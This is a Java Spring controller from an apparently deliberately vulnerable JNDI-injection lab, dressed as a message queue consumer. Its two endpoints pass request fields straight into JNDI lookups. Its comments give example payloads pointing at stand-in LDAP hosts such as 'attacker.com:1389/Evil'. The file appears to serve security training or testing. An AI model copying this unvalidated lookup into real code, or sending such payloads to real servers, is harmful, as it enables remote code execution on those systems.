package com.jndilab.vuln.controller;

import com.jndilab.vuln.service.JndiLookupService;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.web.bind.annotation.*;

import javax.naming.NamingException;
import java.util.Map;

/**
 * Business scenario: Message queue consumer.
 * Processes messages from a queue; message payloads can contain
 * JNDI resource references that the consumer resolves.
 *
 * Real-world analogue: JMS / Kafka consumers that deserialize
 * or resolve JNDI references embedded in message headers/body.
 */
@RestController
@RequestMapping("/api/messages")
public class MessageController {

    @Autowired
    private JndiLookupService jndiService;

    /**
     * POST /api/messages/process
     * Body: {"resource":"ldap://attacker.com:1389/Evil", "data":"..."}
     *
     * The consumer looks up the "resource" URL to fetch processing instructions.
     */
    @PostMapping("/process")
    public String processMessage(@RequestBody Map<String, String> body) {
        String resource = body.getOrDefault("resource", "ldap://localhost/o=default");
        try {
            Object instructions = jndiService.direct(resource);
            return "Message processed with resource: " + instructions;
        } catch (NamingException e) {
            return "Resource resolution failed: " + e.getMessage();
        }
    }

    /**
     * POST /api/messages/headers
     * Body: {"destination":"queue/orders", "replyTo":"ldap://attacker/Evil"}
     *
     * JMS-style: replyTo / destination headers can be JNDI names.
     */
    @PostMapping("/headers")
    public String processHeaders(@RequestBody Map<String, String> body) {
        String replyTo = body.getOrDefault("replyTo", "queue/reply");
        String destination = body.getOrDefault("destination", "queue/default");
        try {
            Object replyCtx = jndiService.direct(replyTo);
            Object destCtx = jndiService.direct(destination);
            return "Headers resolved: replyTo=" + replyCtx + ", dest=" + destCtx;
        } catch (NamingException e) {
            return "Header resolution failed: " + e.getMessage();
        }
    }
}
